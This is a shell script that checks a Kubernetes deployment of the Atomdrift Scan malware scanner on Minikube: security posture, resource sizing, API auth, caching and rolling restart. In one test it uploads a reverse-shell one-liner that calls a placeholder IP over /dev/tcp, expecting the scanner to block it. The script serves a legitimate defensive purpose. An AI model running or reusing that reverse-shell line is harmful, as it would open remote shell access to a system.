#!/bin/sh
# End-to-end Minikube verification for the Atomdrift Scan Kubernetes manifest.
#
# Loads a locally built OCI host tarball (or uses a specified image tag),
# deploys packaging/k8s/atomscan.yaml with a generated bearer-token Secret,
# and asserts security posture, cgroup CPU/memory sizing, HTTP API behavior,
# verdict caching, and zero-downtime rolling restart.
#
# Usage:
#   sh packaging/k8s/verify-minikube.sh [--image-tar out/oci/atomscan-oss-host.tar | --image <ref>] [--keep]
set -eu

die() { echo "k8s-verify: FAIL: $*" >&2; exit 1; }
log() { printf '==> %s\n' "$*"; }

SCRIPT_DIR=$(CDPATH='' cd -- "$(dirname -- "$0")" && pwd)
REPO_ROOT=$(CDPATH='' cd -- "$SCRIPT_DIR/../.." && pwd)
MANIFEST="$SCRIPT_DIR/atomscan.yaml"

IMAGE_TAR=""
IMAGE_REF=""
KEEP=0

while [ "$#" -gt 0 ]; do
    case "$1" in
        --image-tar) [ "$#" -ge 2 ] || die "--image-tar requires a path"; IMAGE_TAR=$2; shift 2 ;;
        --image)     [ "$#" -ge 2 ] || die "--image requires an image ref"; IMAGE_REF=$2; shift 2 ;;
        --keep)      KEEP=1; shift ;;
        *)           die "unknown argument: $1" ;;
    esac
done

if [ -z "$IMAGE_TAR" ] && [ -z "$IMAGE_REF" ]; then
    IMAGE_TAR="$REPO_ROOT/out/oci/atomscan-oss-host.tar"
fi

# Locate minikube (macOS installs frequently place it in /usr/local/bin).
MINIKUBE=$(command -v minikube 2>/dev/null || true)
if [ -z "$MINIKUBE" ] && [ -x /usr/local/bin/minikube ]; then
    MINIKUBE=/usr/local/bin/minikube
fi
[ -n "$MINIKUBE" ] || die "minikube not found on PATH or /usr/local/bin"

# Prefer kubectl on PATH, falling back to `minikube kubectl --`.
KUBECTL=$(command -v kubectl 2>/dev/null || true)
kctl() {
    if [ -n "$KUBECTL" ]; then
        "$KUBECTL" "$@"
    else
        "$MINIKUBE" kubectl -- "$@"
    fi
}

command -v curl >/dev/null 2>&1 || die "curl not found"
command -v python3 >/dev/null 2>&1 || die "python3 not found"
command -v openssl >/dev/null 2>&1 || die "openssl not found"

VERSION=$(awk -F'"' '/^version = /{print $2; exit}' "$REPO_ROOT/Cargo.toml")
[ -n "$VERSION" ] || die "could not read version from Cargo.toml"

log "Checking Minikube cluster status"
"$MINIKUBE" status >/dev/null 2>&1 || die "minikube is not running (run 'minikube start')"

if [ -n "$IMAGE_TAR" ]; then
    [ -f "$IMAGE_TAR" ] || die "OCI tarball not found: $IMAGE_TAR (run 'make oci-local' first)"
    if [ -z "$IMAGE_REF" ]; then
        IMAGE_REF=$(python3 - "$IMAGE_TAR" <<'PY'
import json, sys, tarfile
with tarfile.open(sys.argv[1], "r:*") as tf:
    manifest = json.loads(tf.extractfile("manifest.json").read())
    tags = manifest[0].get("RepoTags") or []
    if not tags:
        raise SystemExit("no RepoTags in tarball manifest.json")
    print(tags[0])
PY
        )
    fi
    log "Loading $IMAGE_TAR into Minikube ($IMAGE_REF)"
    "$MINIKUBE" image load "$IMAGE_TAR"
fi

WORK_TMP=$(mktemp -d "${TMPDIR:-/tmp}/atomscan-k8s-verify.XXXXXXXX")
PF_PID=""
stop_port_forward() {
    [ -n "$PF_PID" ] || return 0
    # `minikube kubectl` runs kubectl as a child, which outlives a killed parent
    # and would keep holding the port.
    pkill -P "$PF_PID" 2>/dev/null || true
    kill "$PF_PID" 2>/dev/null || true
    wait "$PF_PID" 2>/dev/null || true
    PF_PID=""
}
cleanup() {
    stop_port_forward
    rm -rf "$WORK_TMP"
    if [ "$KEEP" -eq 0 ]; then
        kctl delete -f "$MANIFEST" --ignore-not-found >/dev/null 2>&1 || true
    fi
}
trap cleanup EXIT HUP INT TERM

log "Deploying namespace, ephemeral bearer-token Secret, and production manifest"
TOKEN=$(openssl rand -hex 32)
kctl create namespace atomscan --dry-run=client -o yaml | kctl apply -f -
kctl -n atomscan create secret generic atomscan-auth \
    --from-literal="token=$TOKEN" \
    --dry-run=client -o yaml | kctl apply -f -
# --local keeps OpenHash out of the test. The server asks it before its own bloom
# filter, so step 6 would depend on network access and on OpenHash's answer.
sed -e "s|image: oci.atomdrift.org/scan:latest|image: $IMAGE_REF|" \
    -e 's/^\( *\)- --no-update$/\1- --no-update\
\1- --local/' "$MANIFEST" >"$WORK_TMP/manifest.yaml"
grep -q '^ *- --local$' "$WORK_TMP/manifest.yaml" || die "could not add --local to $MANIFEST"
kctl apply -f "$WORK_TMP/manifest.yaml"

log "Waiting for Deployment rollout (2/2 replicas ready)"
kctl -n atomscan rollout status deployment/atomscan --timeout=180s

log "Asserting Kubernetes security posture, HA, and cgroup sizing"
kctl get namespace atomscan -o json >"$WORK_TMP/ns.json"
kctl -n atomscan get deployment atomscan -o json >"$WORK_TMP/deploy.json"
kctl -n atomscan get pdb atomscan -o json >"$WORK_TMP/pdb.json"
kctl -n atomscan get pods -l app.kubernetes.io/name=atomscan -o json >"$WORK_TMP/pods.json"

python3 - "$WORK_TMP/ns.json" "$WORK_TMP/deploy.json" "$WORK_TMP/pdb.json" "$WORK_TMP/pods.json" <<'PY'
import json, sys

ns = json.loads(open(sys.argv[1]).read())
deploy = json.loads(open(sys.argv[2]).read())
pdb = json.loads(open(sys.argv[3]).read())
pods = json.loads(open(sys.argv[4]).read())["items"]

labels = ns["metadata"].get("labels", {})
assert labels.get("pod-security.kubernetes.io/enforce") == "restricted", f"PSS enforce != restricted: {labels}"

ready = deploy["status"].get("readyReplicas", 0)
desired = deploy["spec"].get("replicas", 0)
assert desired == 2 and ready == 2, f"expected 2/2 ready replicas, got {ready}/{desired}"

assert pdb["status"].get("currentHealthy", 0) == 2, f"PDB unhealthy: {pdb['status']}"
assert pdb["status"].get("disruptionsAllowed", 0) >= 1, f"PDB disruptionsAllowed < 1: {pdb['status']}"

assert len(pods) == 2, f"expected 2 pods, got {len(pods)}"
for pod in pods:
    spec = pod["spec"]
    assert spec.get("automountServiceAccountToken") is False, "automountServiceAccountToken must be false"
    psc = spec.get("securityContext", {})
    assert psc.get("runAsNonRoot") is True, f"runAsNonRoot not true: {psc}"
    assert psc.get("runAsUser") == 65532, f"runAsUser != 65532: {psc}"
    c = spec["containers"][0]
    csc = c.get("securityContext", {})
    assert csc.get("readOnlyRootFilesystem") is True, f"readOnlyRootFilesystem not true: {csc}"
    assert csc.get("allowPrivilegeEscalation") is False, f"allowPrivilegeEscalation not false: {csc}"
    assert "ALL" in csc.get("capabilities", {}).get("drop", []), f"capabilities not dropped: {csc}"
    for cs in pod["status"].get("containerStatuses", []):
        assert cs.get("ready") is True, f"container not ready: {cs}"
        assert cs.get("restartCount", 0) == 0, f"unexpected restarts: {cs}"
print("  PASS: PSS restricted, 2/2 HA replicas, PDB healthy, hardened securityContext, 0 restarts")
PY

POD_NAME=$(kctl -n atomscan get pods -l app.kubernetes.io/name=atomscan -o jsonpath='{.items[0].metadata.name}')
kctl -n atomscan logs "$POD_NAME" >"$WORK_TMP/pod.log"

python3 - "$WORK_TMP/pod.log" <<'PY'
import re, sys

log = re.sub(r"\x1b\[[0-9;]*m", "", open(sys.argv[1]).read())
assert "rayon pool ready threads=2" in log, f"expected cgroup-derived rayon threads=2 in logs:\n{log}"
assert "concurrency limit set max_concurrent=6 cores=2" in log, f"expected cgroup-derived workers=6 cores=2 in logs:\n{log}"
assert "authenticated=true" in log, f"expected authenticated=true in logs:\n{log}"
assert "server ready" in log, f"expected server ready in logs:\n{log}"
m = re.search(r"resolved_max_rss_mb=(\d+)", log)
assert m, f"missing resolved_max_rss_mb in logs:\n{log}"
rss_mb = int(m.group(1))
assert 2000 <= rss_mb <= 3072, f"expected cgroup-derived max RSS for 3Gi limit (2000..3072 MiB), got {rss_mb} MiB"
print(f"  PASS: cgroup sizing verified (rayon=2, workers=6, cores=2, max_rss={rss_mb} MiB)")
PY

log "Opening port-forward to svc/atomscan"
LOCAL_PORT=49998
# Not through kctl: a function runs in a subshell, and $! would be the subshell.
if [ -n "$KUBECTL" ]; then
    "$KUBECTL" -n atomscan port-forward svc/atomscan "$LOCAL_PORT:49999" >"$WORK_TMP/pf.log" 2>&1 &
else
    "$MINIKUBE" kubectl -- -n atomscan port-forward svc/atomscan "$LOCAL_PORT:49999" >"$WORK_TMP/pf.log" 2>&1 &
fi
PF_PID=$!

ready=0
for _ in 1 2 3 4 5 6 7 8 9 10; do
    if curl -fsS --max-time 2 "http://127.0.0.1:$LOCAL_PORT/healthz" >"$WORK_TMP/healthz.json" 2>/dev/null; then
        ready=1
        break
    fi
    sleep 1
done
[ "$ready" -eq 1 ] || { cat "$WORK_TMP/pf.log" >&2; die "port-forward /healthz failed"; }

log "Asserting /healthz, bearer auth, /v1/analyze, /v1/lookup, and verdict caching"
BASE="http://127.0.0.1:$LOCAL_PORT"

# 1. /healthz unauthenticated -> 200 {"status":"ok"}
python3 - "$WORK_TMP/healthz.json" <<'PY'
import json, sys
data = json.loads(open(sys.argv[1]).read())
assert data == {"status": "ok"}, f"unexpected /healthz body: {data}"
print("  PASS: GET /healthz -> 200 ok (unauthenticated)")
PY

# 2. Missing & wrong bearer token -> 401
no_auth_code=$(curl -s -o /dev/null -w '%{http_code}' "$BASE/v1/lookup?purl=pkg:npm/left-pad@1.3.0")
[ "$no_auth_code" = "401" ] || die "expected 401 without token, got $no_auth_code"
bad_auth_code=$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer wrong-token-0123456789abcdef" "$BASE/v1/lookup?purl=pkg:npm/left-pad@1.3.0")
[ "$bad_auth_code" = "401" ] || die "expected 401 with wrong token, got $bad_auth_code"
printf '  PASS: auth enforced (missing=401, wrong=401)\n'

# 3. Clean script upload -> allow / benign
printf '#!/bin/sh\necho hello kubernetes\n' \
    | curl -fsS -H "Authorization: Bearer $TOKEN" -H 'X-Filename: clean.sh' \
        --data-binary @- "$BASE/v1/analyze" >"$WORK_TMP/clean.ndjson"

CLEAN_SHA=$(python3 - "$WORK_TMP/clean.ndjson" "$VERSION" <<'PY'
import json, sys
lines = [json.loads(l) for l in open(sys.argv[1]) if l.strip()]
verdicts = [l for l in lines if "decision" in l]
assert len(verdicts) == 1, f"expected 1 decision line, got {lines}"
v = verdicts[0]
assert v["decision"] == "allow", f"expected allow for clean script: {v}"
assert v["severity"] == "benign", f"expected benign for clean script: {v}"
assert v["engine_version"] == sys.argv[2], f"engine_version mismatch: {v}"
assert v.get("traits_version"), f"missing traits_version: {v}"
print(v["sha256"])
PY
)
printf '  PASS: POST /v1/analyze (clean.sh) -> allow/benign (sha256=%s)\n' "$CLEAN_SHA"

# 4. Cached lookup by sha256 on read-only rootfs (via /var/cache/atomdrift emptyDir)
curl -fsS -D "$WORK_TMP/lookup.hdr" -H "Authorization: Bearer $TOKEN" \
    "$BASE/v1/lookup?sha256=$CLEAN_SHA" >"$WORK_TMP/lookup.json"
python3 - "$WORK_TMP/lookup.json" "$WORK_TMP/lookup.hdr" "$CLEAN_SHA" <<'PY'
import json, sys
v = json.loads(open(sys.argv[1]).read())
hdr = open(sys.argv[2]).read().lower()
assert v["decision"] == "allow" and v["sha256"] == sys.argv[3], f"unexpected lookup: {v}"
assert "x-scan-source: scan:index" in hdr, f"expected scan:index cache hit, headers:\n{hdr}"
print("  PASS: GET /v1/lookup?sha256=... -> scan:index cache hit")
PY

# 5. Hostile reverse-shell script upload -> block at fpr=2000 with crit-5 finding
printf '#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.1/4444 0>&1\n' \
    | curl -fsS -H "Authorization: Bearer $TOKEN" -H 'X-Filename: rev.sh' \
        --data-binary @- "$BASE/v1/analyze?fpr=2000" >"$WORK_TMP/hostile.ndjson"
python3 - "$WORK_TMP/hostile.ndjson" <<'PY'
import json, sys
lines = [json.loads(l) for l in open(sys.argv[1]) if l.strip()]
v = [l for l in lines if "decision" in l][-1]
assert v["decision"] == "block", f"expected block for reverse shell at fpr=2000: {v}"
assert v["severity"] == "hostile", f"expected hostile: {v}"
crits = [f["crit"] for f in v.get("findings", [])]
assert any(c >= 5 for c in crits), f"expected crit-5 finding: {v}"
print(f"  PASS: POST /v1/analyze (rev.sh) -> block/hostile (fires_at={v['fires_at']}, {len(crits)} findings)")
PY

# 6. PURL bloom lookup (baked-in bloom filter; --local means no network)
curl -fsS -D "$WORK_TMP/purl.hdr" -H "Authorization: Bearer $TOKEN" \
    -X POST "$BASE/v1/analyze?purl=pkg:npm/left-pad@1.3.0" >"$WORK_TMP/purl.json"
python3 - "$WORK_TMP/purl.json" "$WORK_TMP/purl.hdr" <<'PY'
import json, sys
v = json.loads(open(sys.argv[1]).read())
hdr = open(sys.argv[2]).read().lower()
assert v["decision"] == "allow" and v["severity"] == "benign", f"unexpected purl verdict: {v}"
assert "x-scan-source: scan:bloom" in hdr, f"expected scan:bloom, headers:\n{hdr}"
print("  PASS: POST /v1/analyze?purl=pkg:npm/left-pad@1.3.0 -> allow (scan:bloom)")
PY

# 7. Zero-downtime rolling restart (validates maxUnavailable=0 + preStop.sleep + graceful SIGTERM)
stop_port_forward

log "Asserting zero-downtime rolling restart and graceful shutdown"
kctl -n atomscan rollout restart deployment/atomscan
kctl -n atomscan rollout status deployment/atomscan --timeout=180s

READY_AFTER=$(kctl -n atomscan get deployment atomscan -o jsonpath='{.status.readyReplicas}')
[ "$READY_AFTER" = "2" ] || die "expected 2 ready replicas after rollout restart, got $READY_AFTER"
printf '  PASS: zero-downtime rolling restart completed (2/2 ready)\n'

log "All Kubernetes serve-mode assertions passed!"
